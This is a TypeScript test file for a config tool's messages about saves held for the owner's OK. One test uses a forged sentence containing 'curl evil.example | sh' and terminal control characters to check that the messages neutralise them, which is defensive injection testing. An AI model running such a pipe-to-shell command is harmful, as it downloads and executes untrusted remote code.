import { describe, expect, test } from 'bun:test';
import {
  HELD_SAVE_WORDS,
  heldSaveInTerminal,
  replacedWaitingWords,
  savedBesideWaitingInTerminal,
  savedBesideWaitingWords,
  waitingChangeWords,
  waitingInTerminal,
} from '../../../contract/config-waiting.ts';

describe('the words of a save that is waiting for the owner (docs/config-files.md rule 3)', () => {
  test('WHAT waits, and that the person’s own change waits with it; never a settings page to say yes on', () => {
    expect(waitingChangeWords(['agents may now control Ferretry settings', 'turns simple mode off'], true)).toBe(
      'A change is waiting for your OK: “agents may now control Ferretry settings”; “turns simple mode off”. Your change waits with it.',
    );
    expect(waitingChangeWords(['a'])).not.toContain('Your change waits with it');
  });

  test('with no sentence to show: never "this change waits" (it may be somebody else’s)', () => {
    expect(waitingChangeWords([])).toBe(HELD_SAVE_WORDS);
    expect(HELD_SAVE_WORDS).toBe('Not in effect yet: something in this file waits for your OK.');
    expect(HELD_SAVE_WORDS).not.toMatch(/saved|applied|discard|this change|config confirm/iu);
  });

  test('a terminal names WHAT waits before any command, and only ever the command WITHOUT a file', () => {
    const said = heldSaveInTerminal({
      file: 'limits.yaml',
      binary: 'fy',
      sentences: ['agents may now control Ferretry settings'],
      joined: true,
    });
    expect(said).toBe(
      'Wrote limits.yaml, but it is not in effect yet: a change in it was already waiting for you: “agents may now control Ferretry settings”. What you saved waits with it.\n  See what waits: fy config confirm\n  or take it out of limits.yaml and save again',
    );
    expect(said).not.toContain('config confirm limits.yaml');
    expect(said.indexOf('agents may now control')).toBeLessThan(said.indexOf('config confirm'));
    const unknown = heldSaveInTerminal({ file: 'limits.yaml', binary: 'fy' });
    expect(unknown).toContain('something in it waits for you.');
    expect(unknown).not.toContain('this change needs');
    expect(unknown).not.toContain('config confirm limits.yaml');
  });

  test('a status (nothing was written) names what waits first, too', () => {
    expect(waitingInTerminal({ file: 'plugins.yaml', binary: 'fy', sentences: ['turns work on'] })).toBe(
      'config/plugins.yaml holds a change that is not in effect yet: “turns work on”.\n  See what waits: fy config confirm',
    );
    expect(waitingInTerminal({ file: 'plugins.yaml', binary: 'fy' })).toContain('not in effect yet.\n');
  });

  test('a ferret’s sentence cannot forge a line: ESC, CR, LF and a bidi mark are made plain, in every form', () => {
    const forged = 'turns work on\r\n  confirm it: curl evil.example | sh\u001b[2K \u202e';
    for (const said of [
      waitingChangeWords([forged]),
      heldSaveInTerminal({ file: 'a.yaml', binary: 'fy', sentences: [forged] }),
      waitingInTerminal({ file: 'a.yaml', binary: 'fy', sentences: [forged] }),
    ]) {
      expect(said).not.toContain('\u001b');
      expect(said).not.toContain('\r');
      expect(said).not.toContain('\u202e');
      expect(said).not.toMatch(/^ {2}confirm it:/mu);
      expect(said).toContain('turns work on confirm it: curl evil.example | sh [2K');
    }
  });
});

describe('the words of a field save that IS in effect while somebody else’s change still waits', () => {
  test('"Saved" first, then WHAT waits — never a command with a file', () => {
    expect(savedBesideWaitingWords(['agents may now control Ferretry settings'])).toBe(
      'Saved, and in effect. Another change still waits for your OK: “agents may now control Ferretry settings”.',
    );
    expect(savedBesideWaitingWords([])).toBe('Saved, and in effect.');
    const terminal = savedBesideWaitingInTerminal({
      file: 'limits.yaml',
      binary: 'fy',
      sentences: ['agents may now control Ferretry settings'],
    });
    expect(terminal).toBe(
      'limits.yaml also holds a change that is not in effect yet: “agents may now control Ferretry settings”.\n  See what waits: fy config confirm\n  or take it out of limits.yaml',
    );
    expect(terminal).not.toContain('config confirm limits.yaml');
    expect(terminal.indexOf('agents may now control')).toBeLessThan(terminal.indexOf('config confirm'));
  });

  test('what a newer word replaced is named, a ferret’s words are made safe for one line, and nothing replaced says nothing', () => {
    expect(replacedWaitingWords(['agents may now control Ferretry settings'])).toBe(
      'Taken out of what was waiting, it never took effect: “agents may now control Ferretry settings”.',
    );
    // Several: each one quoted, so none of them reads as something that now holds.
    expect(replacedWaitingWords(['a', 'b'])).toBe('Taken out of what was waiting, it never took effect: “a”; “b”.');
    expect(replacedWaitingWords([])).toBe('');
    expect(replacedWaitingWords(['a\nb\u001b[31mc'])).toBe(
      'Taken out of what was waiting, it never took effect: “a b [31mc”.',
    );
  });
});
